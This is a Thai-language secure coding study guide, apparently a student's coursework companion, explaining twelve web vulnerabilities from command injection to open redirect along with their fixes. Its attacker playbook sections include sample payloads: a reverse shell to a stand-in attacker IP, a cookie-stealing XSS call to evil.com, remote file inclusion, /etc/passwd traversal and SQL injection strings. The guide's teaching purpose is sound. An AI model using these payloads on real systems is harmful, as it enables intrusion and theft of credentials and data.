# คู่มือเจาะลึก Secure Coding & Web Vulnerabilities (Part A: Educational Deep Dive)

> **เป้าหมายของเอกสารฉบับนี้:**  
> เอกสารนี้จัดทำขึ้นควบคู่กับรายงานผล [`part_a_report.md`](file:///workspaces/software_architecture/security/final_term/part_a_report.md) เพื่อให้คุณไม่เพียงแค่ "ส่งงานเสร็จ" แต่ **"เข้าใจอย่างถ่องแท้ถึงแก่นแท้ของความปลอดภัย"** นำไปต่อยอดใช้ทำงานจริง สอบวิชานี้ หรือออกแบบระบบซอฟต์แวร์ระดับ Production ได้อย่างมั่นใจ

---

## สารบัญ (Table of Contents)
1. [แก่นความคิดหลัก: ทำไมเว็บถึงโดนแฮก? (The Root Cause of Insecurity)](#1-แก่นความคิดหลัก-ทำไมเว็บถึงโดนแฮก)
2. [กฎเหล็ก 4 ข้อของ Secure Architecture](#2-กฎเหล็ก-4-ข้อของ-secure-architecture)
3. [เจาะลึก 12 ช่องโหว่: เบื้องหลัง, ทริคคนแฮก, กับดักแก้ผิดวิธี, และการป้องกันจริง](#3-เจาะลึก-12-ช่องโหว่)
   - [01. OS Command Injection](#vulnerability-01-os-command-injection)
   - [02. Classic SQL Injection](#vulnerability-02-classic-sql-injection)
   - [03. Blind SQL Injection (Boolean & Time-Based)](#vulnerability-03-blind-sql-injection)
   - [04. Reflected XSS](#vulnerability-04-reflected-xss)
   - [05. Stored XSS](#vulnerability-05-stored-xss)
   - [06. DOM-based XSS](#vulnerability-06-dom-based-xss)
   - [07. Cross-Site Request Forgery (CSRF)](#vulnerability-07-cross-site-request-forgery-csrf)
   - [08. File Inclusion & Path Traversal (LFI / RFI)](#vulnerability-08-file-inclusion--path-traversal-lfi--rfi)
   - [09. Unrestricted File Upload](#vulnerability-09-unrestricted-file-upload)
   - [10. Broken Authentication & Brute Force](#vulnerability-10-broken-authentication--brute-force)
   - [11. Weak Session Identifiers](#vulnerability-11-weak-session-identifiers)
   - [12. Open HTTP Redirect](#vulnerability-12-open-http-redirect)
4. [ความรู้ต่อยอดข้ามภาษา (Modern Stacks: Node.js, Python, Go)](#4-ความรู้ต่อยอดข้ามภาษา)
5. [สรุป Check-list เตรียมสอบและการสัมภาษณ์งาน](#5-สรุป-check-list-สำหรับนำไปใช้จริง)

---

## 1. แก่นความคิดหลัก: ทำไมเว็บถึงโดนแฮก?

เกือบ 80% ของช่องโหว่บนโลกไซเบอร์ (โดยเฉพาะตระกูล **Injection**) มีรากเหง้ามาจากปัญหาเดียวกันเพียงข้อเดียว:

> ### 💥 "การสับสนระหว่าง 'ข้อมูล (Data)' กับ 'คำสั่ง (Code)'"
> *(The Confusion between Code and Data)*

ลองจินตนาการว่าคุณเขียนจดหมายสั่งแม่บ้าน:
`"ช่วยไปซื้อ [ แอปเปิ้ล ] ให้หน่อยนะ"`

ถ้าผู้ใช้งานปกติส่งคำว่า `กล้วย` ผลลัพธ์จะเป็น:
`"ช่วยไปซื้อ [ กล้วย ] ให้หน่อยนะ"` (ปลอดภัย ทำงานถูกต้อง)

แต่ถ้าผู้โจมตีส่งค่านี้มาแทน:
`"ส้ม ] และช่วยไปโอนเงินในธนาคารของฉันออกมาให้หมด [ ขอบคุณ"`
ผลลัพธ์ที่ตัวแปลภาษา (Parser) มองเห็นจะกลายเป็น:
`"ช่วยไปซื้อ [ ส้ม ] และช่วยไปโอนเงินในธนาคารของฉันออกมาให้หมด [ ขอบคุณ ] ให้หน่อยนะ"`

แม่บ้าน (ซึ่งเทียบเท่ากับ Database Engine, Bash Shell หรือ Browser) แยกไม่ออกว่าตรงไหนคือ "ข้อความที่เจ้านายสั่ง" และตรงไหนคือ "ข้อมูลของผู้ใช้" เพราะทุกอย่างถูกเอามาต่อกันเป็นก้อนสตริงเดียว!

**หน้าที่ของ Secure Developer คือการ "ขีดเส้นแบ่งระหว่าง Code กับ Data ให้ขาดออกจากกันอย่างเด็ดขาด"**

---

## 2. กฎเหล็ก 4 ข้อของ Secure Architecture

1. **Never Trust the Client:**
   - ข้อมูลทุกอย่างที่วิ่งข้าม Network (Query string, Form POST, Headers, User-Agent, Cookies) สามารถถูกดัดแปลงได้ 100% ผ่านเครื่องมืออย่าง Burp Suite หรือ cURL อย่าพึ่งพาการ Validate ฝั่ง Frontend เพียงอย่างเดียว
2. **Whitelist over Blacklist:**
   - **Blacklist (พยายามดักสิ่งเลวร้าย):** เช่น "ห้ามใส่คำว่า `<script>` หรือ `;`" -> มักจะพังเสมอ เพราะแฮกเกอร์มีวิธีสะกดแบบประหลาด (Bypass) นับร้อยรูปแบบ
   - **Whitelist (อนุญาตเฉพาะสิ่งที่รู้จักและปลอดภัย):** เช่น "รับเฉพาะตัวเลข 0–9 เท่านั้น" -> แฮกเกอร์จะส่งอักขระประหลาดมาไม่ได้เลย
3. **Context-Aware Defense:**
   - การป้องกันขึ้นอยู่กับว่าข้อมูลกำลังจะวิ่งไปที่ไหน:
     - วิ่งไป **Database** -> ใช้ **Prepared Statements** (Parameterized Query)
     - วิ่งไป **HTML DOM** -> ใช้ **HTML Entity Encoding**
     - วิ่งไป **Operating System Shell** -> **ห้ามใช้ Shell** หรือใช้ Parameter Array
4. **Defense in Depth (การป้องกันหลายชั้น):**
   - อย่าหวังพึ่งประตูด่านเดียว ถ้าชั้นแรกหลุด ชั้นที่สองต้องช่วยกันไว้ได้ เช่น แม้จะหลุด XSS แต่ถ้าเปิดแฟล็ก Cookie `HttpOnly` แฮกเกอร์ก็ขโมย Session ไม่ได้ เป็นต้น

---

## 3. เจาะลึก 12 ช่องโหว่

---

### Vulnerability 01: OS Command Injection

#### 💡 อุปมาอุปไมย (Metaphor):
เหมือนเราบอกคนขับรถว่า *"ขับพาเพื่อนไปส่งที่ [ ปลายทาง ] หน่อยนะ"*  
คนร้ายตอบว่า: *"สยาม ; แล้วจุดไฟเผารถทิ้ง"*  
คนขับรถที่ซื่อเกินไปจะขับไปสยาม พอถึงสยามก็จุดไฟเผารถทันทีตามคำสั่งที่แถมมา

#### 🔍 เบื้องหลังการทำงาน (How it works):
ในโค้ดมีคำสั่ง:
```php
shell_exec( "ping -c 4 " . $target );
```
เมื่อผู้โจมตีส่ง `127.0.0.1; whoami` ระบบปฏิบัติการจะแตกคำสั่งออกมาเป็น 2 คำสั่งที่รันต่อกัน:
1. `ping -c 4 127.0.0.1` (รันเสร็จแล้วจบคำสั่งที่เครื่องหมาย `;`)
2. `whoami` (รันคำสั่งใหม่ด้วยสิทธิ์ของ Web Server เช่น `www-data` ทันที!)

#### 😈 The Attacker's Playbook (เทคนิคคนเจาะ):
1. **คั่นคำสั่ง (Command Separators):** `;`, `&`, `&&`, `|`, `||`
2. **รันคำสั่งซ้อน (Subshell Execution):** `` `whoami` `` หรือ `$(whoami)`
3. **เลี่ยง Space Bar (เมื่อมีฟิลเตอร์ดัก space):** `${IFS}`, `$IFS$9`, `<` (เช่น `cat</etc/passwd`)
4. **Reverse Shell:** ส่งคำสั่งให้เครื่องเหยื่อต่อ Connection กลับมาที่เครื่องแฮกเกอร์ เช่น:
   `127.0.0.1; bash -i >& /dev/tcp/attacker_ip/4444 0>&1`

#### ⚠️ กับดัก "แก้ผิดวิธี" (Fake Fix):
- *เขียน Regex ดักคำสั่ง `;` หรือ `&&`:* แฮกเกอร์จะเปลี่ยนไปใช้ Newline character (`%0a`) หรือแทรก Pipe (`|`) หรือ Backtick (`` ` ``) แทน

#### 🛡️ วิธีแก้จริงที่ถูกต้อง (The True Fix):
1. **Strict Input Whitelisting:** โค้ด DVWA Impossible ทำสิ่งที่ถูกต้องที่สุดคือ **แตกแยกชิ้นส่วนของ IP** (`explode(".", $target)`) แล้วเช็คว่ามี 4 ตัว และทุกตัวต้องเป็นตัวเลข (`is_numeric()`) จากนั้นค่อยนำมาประกอบร่างใหม่ (`$octet[0].$octet[1]...`) ส่งผลให้อักขระพิเศษทุกชนิดถูกทิ้งไปหมด
2. **หลีกเลี่ยง Shell Execution:** หากต้องรันจริง ให้เลี่ยงการส่ง String ผ่าน Shell แต่ใช้ฟังก์ชันที่มี argument array เช่น `proc_open()` ใน PHP หรือ `subprocess.run(["ping", "-c", "4", target])` ใน Python (ซึ่งไม่เรียก `/bin/sh` มา parse)

---

### Vulnerability 02: Classic SQL Injection

#### 💡 อุปมาอุปไมย:
เหมือนตำรวจสั่งด่านตรวจว่า *"จับคนที่ชื่อ [ นายแดง ]"*  
ผู้ร้ายตอบว่า *"นายแดง ' หรือ 1=1 --"*  
ด่านตรวจคำนวณตรรกศาสตร์: *"จับคนที่ชื่อนายแดง หรือถ้า 1=1 (ซึ่งจริงเสมอ) ให้จับทุกคนเลย"* ผลคือตำรวจจับทุกคนในเมือง

#### 🔍 เบื้องหลังการทำงาน:
```sql
SELECT first_name, last_name FROM users WHERE user_id = '$id';
```
เมื่อส่ง `$id` เป็น `' OR '1'='1`  
SQL ที่ประกอบเสร็จจะเป็น:
```sql
SELECT first_name, last_name FROM users WHERE user_id = '' OR '1'='1';
```
เงื่อนไข `'1'='1'` เป็นจริงทุกแถว ทำให้ SQL คืนค่า Record ของผู้ใช้ทุกคนในตาราง

#### 😈 The Attacker's Playbook:
- **Authentication Bypass:** ใส่ `' OR '1'='1' -- ` ในช่อง Password เพื่อล็อกอินโดยไม่ต้องรู้รหัส
- **UNION-Based SQLi:** เชื่อมตารางอื่นเพื่อดึงข้อมูลลับ:
  `' UNION SELECT null, concat(user, ':', password) FROM users -- `
- **Database Fingerprinting:** ใช้ฟังก์ชันประจำค่าย เช่น `version()`, `@@version`, `sqlite_version()` เพื่อดูว่าเป็น MySQL, MSSQL หรือ Oracle

#### ⚠️ กับดัก "แก้ผิดวิธี" (Fake Fix):
- *ใช้ `mysqli_real_escape_string()`:* ช่วยได้ระดับหนึ่งกับ String ในเครื่องหมาย Quote แต่หากตัวแปรในคำสั่ง SQL **ไม่มีเครื่องหมาย Quote ครอบ** (เช่น `WHERE id = $id`) ฟังก์ชันนี้จะ**กันไม่ได้เลย** เพราะแฮกเกอร์ไม่ต้องใช้ Single Quote `'` ก็ Inject ตัวเลขหรือ Subquery ได้ เช่น `1 OR 1=1`

#### 🛡️ วิธีแก้จริงที่ถูกต้อง:
- **Prepared Statements (Parameterized Query):**
  ```php
  $stmt = $db->prepare('SELECT first_name, last_name FROM users WHERE user_id = :id');
  $stmt->bindParam(':id', $id, PDO::PARAM_INT);
  $stmt->execute();
  ```
  **ทำไมวิธีนี้ถึงไม่มีวันโดนเจาะ?**
  เพราะ Database Engine จะนำ Query Structure ไป Compile เป็น Abstract Syntax Tree (AST) ให้เสร็จก่อน จากนั้นพารามิเตอร์ `:id` จะถูกส่งเข้าไปในฐานะ **Data Literal** เพียว ๆ ไม่ว่าใน `$id` จะมี `' OR 1=1` ดาต้าเบสก็จะมองว่านั่นคือข้อความธรรมดาตัวหนึ่ง ไม่สามารถกระโดดออกมาเป็นคำสั่ง SQL ได้อีก

---

### Vulnerability 03: Blind SQL Injection

#### 💡 อุปมาอุปไมย:
เหมือนคุณแอบถามเพื่อนที่มีความลับผ่านห้องมืด โดยเพื่อนมีกฎว่า *"จะไม่พูดอะไรเลย แค่จะพยักหน้าถ้าถูก และส่ายหน้าถ้าผิด"*  
คุณถามว่า *"รหัสผ่านตัวแรกขึ้นต้นด้วย 'A' ใช่ไหม?"* (เพื่อนส่ายหน้า)  
*"รหัสผ่านตัวแรกขึ้นต้นด้วย 'B' ใช่ไหม?"* (เพื่อนพยักหน้า!)  
ทำแบบนี้ไปเรื่อย ๆ คุณจะรู้ความลับทั้งหมดได้ แม้เพื่อนจะไม่เคยบอกความลับออกมาตรง ๆ เลย

#### 🔍 เบื้องหลังการทำงาน:
ระบบตัดการแสดง Error และไม่ดึงข้อมูลออกมาโชว์ แต่แฮกเกอร์ใช้วิธี **อนุมานตรรกะ (Inference):**
1. **Boolean-based:**
   - ส่ง `1' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE user='admin') = 'a' #`
   - ถ้าหน้าเว็บตอบ "User exists" แปลว่าอักษรตัวแรกคือ `a`
   - ถ้าหน้าเว็บตอบ "User MISSING" แปลว่าไม่ใช่ `a`
2. **Time-based (ถ้าเว็บไม่บอกแม้แต่ True/False):**
   - ส่ง `1' AND IF((SELECT SUBSTRING(password,1,1) FROM users WHERE user='admin')='a', SLEEP(5), 0) #`
   - ถ้าเว็บตอบสนองช้าไป 5 วินาที แสดงว่าทายตัวอักษรถูก!

#### 🛡️ วิธีแก้จริงที่ถูกต้อง:
- วิธีแก้เหมือน Classic SQLi 100% คือ **Prepared Statements** อย่าคิดว่าการซ่อน Error หรือซ่อนข้อมูลหน้าเว็บจะทำให้รอดพ้น เพราะบอทอย่าง `sqlmap` สามารถแกะข้อมูลทั้งก้อนออกมาได้ภายในเวลาไม่กี่นาที

---

### Vulnerability 04 & 05: Reflected & Stored XSS

#### 💡 อุปมาอุปไมย:
- **Reflected XSS:** เหมือนคนร้ายเขียนจดหมายล่องหนส่งมาให้คุณ แล้วบอกคุณว่า *"ช่วยอ่านข้อความในนี้ดัง ๆ ให้ทุกคนในห้องฟังหน่อย"* คนที่อ่านก็คือ Browser ของคุณ และคนที่โดนโจมตีคือตัวคุณคนเดียว
- **Stored XSS:** เหมือนคนร้ายเอาสเปรย์พิษไปพ่นใส่กระดานข่าวของมหาวิทยาลัย ทุกคนที่เดินมาดูกระดานข่าวในวันนั้นจะโดนพิษทุกคนโดยอัตโนมัติ

#### 🔍 เบื้องหลังการทำงาน:
Browser มองทุกอย่างใน HTML เป็นกิ่งก้านของ Object (DOM):
```html
<pre>Hello <?php echo $_GET['name']; ?></pre>
```
ถ้าเหยื่อเปิดลิงก์: `?name=<script>fetch('http://evil.com?c='+document.cookie)</script>`  
Browser แยกไม่ออกว่าแท็ก `<script>` นั้นเป็นของระบบหรือของผู้ใช้ จึงรันคำสั่ง JavaScript ทันที

#### ⚠️ กับดัก "แก้ผิดวิธี" (Fake Fix):
- *ใช้ Regex ตัดคำว่า `<script>` ออก (`str_replace("<script>", "", $input)`):*
  - **Bypass 1 (Nesting):** `<scr<script>ipt>` -> เมื่อถูกตัดตรงกลางออก จะเหลือ `<script>` เหมือนเดิม!
  - **Bypass 2 (Event Handlers):** `<img src=x onerror=alert(1)>` หรือ `<svg onload=alert(1)>` ไม่ต้องใช้คำว่า `script` เลยแม้แต่ตัวเดียว!

#### 🛡️ วิธีแก้จริงที่ถูกต้อง:
1. **HTML Entity Encoding:**
   ```php
   htmlspecialchars($input, ENT_QUOTES | ENT_HTML5, 'UTF-8');
   ```
   แปลง `<` เป็น `&lt;` และ `>` เป็น `&gt;` เบราว์เซอร์จะวาดภาพตัวอักษร `<` ออกมาบนหน้าจอ แต่จะไม่มองว่าเป็น Tag เริ่มต้นของคำสั่ง
2. **Content Security Policy (CSP):**
   ส่ง Header: `Content-Security-Policy: default-src 'self'` เพื่อห้ามเบราว์เซอร์รัน Inline Script
3. **Cookie Flag `HttpOnly`:**
   ตั้งค่า Session Cookie ให้เป็น `HttpOnly` เพื่อให้ JavaScript ไม่สามารถอ่านค่าผ่าน `document.cookie` ได้ แม้จะเกิด XSS ขึ้นก็ตาม

---

### Vulnerability 06: DOM-based XSS

#### 🔍 เบื้องหลังการทำงาน:
ต่างจาก Reflected/Stored XSS ตรงที่ **ข้อมูลไม่ได้ถูกส่งกลับไปให้ Server แปลงผลเลย**!  
โค้ดในเบราว์เซอร์มีลักษณะนี้:
```javascript
var pos = document.URL.indexOf("default=") + 8;
var lang = document.URL.substring(pos);
document.write("<option value='" + lang + "'>" + lang + "</option>");
```
เมื่อผู้โจมตีสร้าง URL: `https://site.com/page.html#default=<script>alert(1)</script>`  
สังเกตเครื่องหมาย `#` (Fragment identifier): **เบราว์เซอร์จะไม่ส่งสตริงหลัง `#` ไปยังเซิร์ฟเวอร์เลย** ดังนั้น Log ของ Server และ Web Application Firewall (WAF) จะไม่มีทางเห็น Payload นี้เลย แต่ JavaScript ในเครื่องของเหยื่อเป็นตัวดึงค่ามารันเอง!

#### 🛡️ วิธีแก้จริงที่ถูกต้อง:
- เลิกใช้ Dangerous Sinks เช่น `document.write()`, `element.innerHTML`, `eval()`
- ใช้ **Safe DOM Sinks** แทน เช่น:
  ```javascript
  element.textContent = lang; // textContent จะแปลงค่าเป็น string บริสุทธิ์เสมอ
  ```

---

### Vulnerability 07: Cross-Site Request Forgery (CSRF)

#### 💡 อุปมาอุปไมย:
เหมือนคุณกำลังล็อกอินระบบธนาคารไว้ในแท็บหนึ่ง จากนั้นคุณเปิดอีกแท็บหนึ่งเพื่ออ่านข่าวเว็บเถื่อน  
เว็บข่าวนั้นมีโค้ดแอบซ่อนส่งคำขอ: *"โอนเงิน 10,000 ไปบัญชีโจร"*  
เบราว์เซอร์ของคุณเห็นว่านี่คือคำขอไปธนาคาร จึงแนบ **บัตรประจำตัว (Session Cookie)** ของคุณไปด้วยอย่างหวังดี ธนาคารเห็นว่ามี Cookie ถูกต้อง จึงทำการโอนเงินให้ทันที!

#### 🔍 เบื้องหลังการทำงาน:
เบราว์เซอร์มีพฤติกรรมดั้งเดิมคือ **"แนบคุกกี้ของโดเมนปลายทางไปกับทุกคำขอเสมอ ไม่ว่าคำขอนั้นจะเริ่มมาจากเว็บไซต์ไหน" (Ambient Authority)**

#### 🛡️ วิธีแก้จริงที่ถูกต้อง:
1. **Anti-CSRF Token (Synchronizer Token Pattern):**
   - เซิร์ฟเวอร์สร้าง Token แบบสุ่มยาว ๆ ผูกไว้กับ Session แล้วแอบฝังไว้ในฟอร์ม `<input type="hidden" name="token" value="abc123xyz">`
   - เมื่อผู้ใช้กด Submit เบราว์เซอร์จะส่ง Token นี้กลับมา
   - เว็บคนร้ายไม่สามารถอ่านค่า Token ในฟอร์มข้ามเว็บได้ (ติดกฎ Same-Origin Policy) ทำให้คนร้ายไม่สามารถปลอม Request ที่มี Token ถูกต้องได้
2. **Cookie `SameSite=Lax` หรือ `Strict`:**
   - บอกเบราว์เซอร์ว่า *"ห้ามส่งคุกกี้นี้ไปเด็ดขาด ถ้าคำขอนั้นไม่ได้ริเริ่มมาจากเว็บไซต์ของเราเอง"*
3. **Re-authentication:**
   - บังคับให้กรอกรหัสผ่านเดิมซ้ำอีกครั้งก่อนเปลี่ยนรหัสผ่านใหม่

---

### Vulnerability 08: File Inclusion & Path Traversal (LFI / RFI)

#### 💡 อุปมาอุปไมย:
เหมือนห้องสมุดที่มีช่องบริการยืมหนังสือ คุณกรอกแบบฟอร์มว่าขอยืม `ประวัติศาสตร์.txt`  
แต่มีคนกรอกว่า `../../../../ห้องเก็บเอกสารลับ/รหัสเซฟ.txt` บรรณารักษ์เดินถอยหลังออกจากห้องสมุด เข้าไปในห้องลับ แล้วหยิบเอกสารลับมาให้อ่านหน้าตาเฉย

#### 🔍 เบื้องหลังการทำงาน:
PHP มีฟังก์ชัน `include($file)` ซึ่งนำเนื้อหาของไฟล์นั้นมาประมวลผลเป็นโค้ด PHP  
- **LFI (Local File Inclusion):** `?page=../../../../etc/passwd` เพื่ออ่านไฟล์ของระบบ หรือ `?page=../../apache/logs/access.log` (ทำ Log Poisoning เพื่อรัน Web Shell)
- **RFI (Remote File Inclusion):** `?page=http://evil.com/shell.txt` (ดึงโค้ดจากเว็บคนร้ายมารันบนเครื่องเราทันที)

#### 🛡️ วิธีแก้จริงที่ถูกต้อง:
- **Strict Whitelist Array:**
  ```php
  $allowed = ['home.php', 'about.php', 'contact.php'];
  if (!in_array($page, $allowed, true)) {
      die("Invalid page!");
  }
  include($page);
  ```
- **ปิดฟังก์ชัน RFI ใน `php.ini`:**
  ```ini
  allow_url_include = Off
  allow_url_fopen = Off
  ```

---

### Vulnerability 09: Unrestricted File Upload

#### 💡 อุปมาอุปไมย:
เหมือนบริษัทอนุญาตให้คนนอกส่ง "รูปถ่ายติดบัตร" เข้ามาในบริษัทได้  
แต่ไม่มีคนแกะซองดู คนร้ายส่ง "ระเบิดเวลา" ที่เขียนป้ายหน้าซองว่า "รูปถ่าย" เข้าไปวางในห้องเซิร์ฟเวอร์ จากนั้นก็สั่งจุดระเบิดจากระยะไกล

#### 🔍 เบื้องหลังการทำงาน:
เมื่อระบบรับไฟล์ `backdoor.php` ไปวางไว้ในไดเรกทอรีที่เว็บเข้าถึงได้ (`/uploads/backdoor.php`)  
เมื่อผู้โจมตีเปิดเบราว์เซอร์ไปที่ `http://victim/uploads/backdoor.php` ตัว Web Server (Apache/Nginx) จะส่งไฟล์นี้ให้ PHP Engine ประมวลผล ทำให้ผู้โจมตีสามารถสั่งรันโค้ดอะไรก็ได้ตามใจชอบ (Remote Code Execution - RCE)

#### ⚠️ กับดัก "แก้ผิดวิธี":
- *เช็คแค่ MIME-Type ที่เบราว์เซอร์ส่งมา (`$_FILES['file']['type'] == 'image/png'):* ปลอมได้ง่ายมากใน Burp Suite
- *เช็คนามสกุลแบบง่าย ๆ:* เช่น ห้าม `.php` แต่แฮกเกอร์จะส่ง `.phtml`, `.php5`, `.phar`, หรือใช้ Double Extension เช่น `shell.php.jpg` (ถ้า Web Server คอนฟิกผิดจะรันเป็น PHP)

#### 🛡️ วิธีแก้จริงที่ถูกต้อง (Full Defense in Depth):
1. **สุ่มเปลี่ยนชื่อไฟล์ใหม่ทั้งหมด (Randomized Name):** เช่น `bin2hex(random_bytes(16)) . '.png'` เพื่อป้องกัน Path Traversal และตัดปัญหาชื่อไฟล์ประหลาด
2. **ตรวจสอบเนื้อหาข้างใน (Magic Bytes / Image Re-creation):** ใช้ GD Library โหลดภาพแล้วเรนเดอร์ใหม่ (`imagecreatefrompng()`) เพื่อทำลายโค้ดสคริปต์ที่แอบฝังใน Metadata
3. **ปิด Execution สิทธิ์ในโฟลเดอร์ Uploads:**
   - ใน Apache ใช้ `.htaccess` สั่ง `php_flag engine off` หรือ `SetHandler none`
   - หรือวางโฟลเดอร์ Uploads ไว้นอกโฟลเดอร์ DocumentRoot เพื่อไม่ให้เปิด URL ตรง ๆ ได้

---

### Vulnerability 10: Broken Authentication & Brute Force

#### 💡 อุปมาอุปไมย:
เหมือนแม่กุญแจที่มีคนยืนกดรหัสลองไปเรื่อย ๆ 10,000 ครั้งต่อวินาทีโดยที่แม่กุญแจไม่มีเสียงเตือน ไม่ล็อกตัวเอง และไม่เหนื่อยเลยสักนิด

#### 🔍 เบื้องหลังการทำงาน:
ระบบล็อกอินที่ดีต้องคำนึงถึง 2 เรื่อง:
1. **ส่งข้อมูลถูกวิธี:** ส่งผ่าน `POST` (ห้ามส่งรหัสผ่านผ่าน `GET` เพราะจะค้างใน URL History, Proxy Cache, และ Server Access Logs)
2. **ชะลอและจำกัดการเดา:** แฮกเกอร์มีพจนานุกรมรหัสผ่านยอดนิยม (`rockyou.txt` มีกว่า 14 ล้านคำ) ถ้าไม่มี Rate Limit คอมพิวเตอร์สามารถเดาจนเจอได้ภายในไม่กี่นาที

#### 🛡️ วิธีแก้จริงที่ถูกต้อง:
1. **Account Lockout:** ผิดครบ 3-5 ครั้ง ให้ล็อกบัญชีชั่วคราว (เช่น 15 นาที)
2. **Progressive Delay (Exponential Backoff):** สุ่มหน่วงเวลา (`sleep()`) เพื่อทำให้สคริปต์อัตโนมัติทำงานได้ช้าลงมหาศาล
3. **ใช้ฟังก์ชันแฮชสมัยใหม่:** เลิกใช้ `md5()` หรือ `sha1()` เพราะถอดด้วย Hashcat/GPU ได้เร็วระดับพันล้านแฮชต่อวินาที ให้หันมาใช้ **Argon2id** หรือ **Bcrypt** (`password_hash()`)

---

### Vulnerability 11: Weak Session Identifiers

#### 💡 อุปมาอุปไมย:
เหมือนร้านกาแฟที่แจกบัตรคิวเลข `101`, `102`, `103`  
คุณได้บัตรคิวเลข `102` คุณก็รู้ทันทีว่าคนข้างหน้าคือเลข `101` คุณเลยเดินไปบอกพนักงานว่า *"ผมคือเบอร์ 101 ขอรับของของเขาหน่อยครับ"*

#### 🔍 เบื้องหลังการทำงาน:
Session ID เปรียบเสมือนกุญแจหลัก (Master Key) ในการยืนยันตัวตนหลังจากล็อกอิน หากกุญแจนี้ถูกสร้างโดยใช้ตัวนับทีละ 1 หรือใช้ฟังก์ชัน `time()` แฮกเกอร์เพียงแค่คำนวณเวลาหรือบวกลบตัวเลข ก็สามารถปลอมเป็น Admin ได้โดยไม่ต้องแฮกรหัสผ่านเลย

#### 🛡️ วิธีแก้จริงที่ถูกต้อง:
1. **Cryptographically Secure Pseudo-Random Number Generator (CSPRNG):**
   ใช้ `random_bytes(32)` สร้างค่าสุ่มความยาว 256 บิต ซึ่งในทางทฤษฎีโอกาสสุ่มชนกันมีค่าน้อยกว่าการถูกฟ้าผ่าหลายเท่า
2. **Cookie Security Attributes:**
   - `Secure`: ส่งผ่าน HTTPS เท่านั้น
   - `HttpOnly`: ห้ามสคริปต์อ่านค่า
   - `SameSite=Strict`: ป้องกัน CSRF

---

### Vulnerability 12: Open HTTP Redirect

#### 💡 อุปมาอุปไมย:
เหมือนป้ายบอกทางอย่างเป็นทางการของมหาวิทยาลัย แต่ใครก็สามารถเอาสติกเกอร์มาแปะเปลี่ยนทิศทางได้  
คนทั่วไปเห็นป้ายของมหาวิทยาลัยก็เชื่อถือ เดินตามป้ายไปโผล่ในซอยเปลี่ยวแล้วโดนปล้น

#### 🔍 เบื้องหลังการทำงาน:
`header("Location: " . $_GET['redirect']);`  
ผู้โจมตีส่งลิงก์:  
`https://www.chula.ac.th/login?redirect=https://evil-phishing-login.com`  
เหยื่อเห็นชื่อโดเมน `chula.ac.th` จึงไว้ใจและกดเข้าไป แต่เบราว์เซอร์จะ Redirect เหยื่อไปยังเว็บปลอมทันที นิยมใช้ร่วมกับการทำ Phishing และการขโมย OAuth Token

#### 🛡️ วิธีแก้จริงที่ถูกต้อง:
- ใช้การแมปด้วย **Internal IDs/Codes** (เช่น `?redirect=1` แทนที่จะเป็น Full URL)
- หากจำเป็นต้องรับ URL ให้ตรวจสอบด้วย `parse_url()` และยอมรับเฉพาะ **Relative Path** (ขึ้นต้นด้วย `/` ตัวเดียว ห้ามขึ้นต้นด้วย `//` ซึ่งเป็น Protocol-relative URL ไปโดเมนอื่น)

---

## 4. ความรู้ต่อยอดข้ามภาษา

เมื่อคุณก้าวออกไปเขียนภาษาอื่นในการทำงานจริง หลักการเหล่านี้จะถูกนำไปใช้อย่างไร?

### 1. Node.js (Express / TypeScript)
- **SQL Injection:** ใช้ ORM/Query Builder เช่น Prisma, Drizzle, หรือ TypeORM (ห้ามต่อสตริงใน `db.query()`)
- **Command Injection:** ห้ามใช้ `child_process.exec()`, ให้ใช้ `child_process.execFile()` หรือ `child_process.spawn()` แทน เพราะไม่เปิด Shell
- **XSS:** หากใช้ React, Next.js หรือ Vue เฟรมเวิร์กจะทำการ Auto-escaping ให้ตามค่าเริ่มต้น (ยกเว้นคุณไปใช้ `dangerouslySetInnerHTML`)

### 2. Python (FastAPI / Django)
- **SQL Injection:** Django ORM ป้องกัน SQLi ให้อัตโนมัติด้วย Parameterized Query
- **Command Injection:** ห้ามใช้ `os.system()` หรือ `subprocess.run(cmd, shell=True)`. ต้องใช้ `subprocess.run(["ping", "-c", "4", target], shell=False)` เสมอ
- **Template XSS:** Jinja2 มี Autoescape เปิดใช้งานเป็นค่าเริ่มต้น

### 3. Go (Golang)
- **SQL Injection:** ใช้ `database/sql` ร่วมกับ placeholder เช่น `db.Query("SELECT ... WHERE id = ?", id)`
- **Command Injection:** `exec.Command("ping", "-c", "4", target)` ปลอดภัยโดยค่าเริ่มต้นเพราะแยก Command กับ Argument ชัดเจน

---

## 5. สรุป Check-list สำหรับนำไปใช้จริง

| สิ่งที่คุณกำลังจะทำ | เช็คลิสต์สิ่งที่ต้องทำทันที |
| :--- | :--- |
| **เขียนคำสั่งติดต่อ Database** | ใช้ Parameterized Query / Prepared Statements 100% |
| **พ่นข้อความที่ User พิมพ์ออกหน้าจอ** | ใช้ Output Encoding ตาม Context (HTML / JS / Attribute) |
| **สร้าง Cookie หรือ Session** | ต้องเปิดแฟล็ก `HttpOnly`, `Secure`, `SameSite` เสมอ |
| **ทำระบบเปลี่ยนรหัสผ่าน / ข้อมูลสำคัญ** | ต้องมี Anti-CSRF Token และถามรหัสผ่านเดิมซ้ำ |
| **ทำระบบรับไฟล์ Upload** | สุ่มชื่อไฟล์ใหม่, เช็ค Magic Bytes, ย้ายออกนอก Web Root, ปิดสิทธิ์ Execute |
| **รับพารามิเตอร์มาเรียกไฟล์หรือเส้นทาง** | ใช้ Hardcoded Whitelist Mapping เท่านั้น |
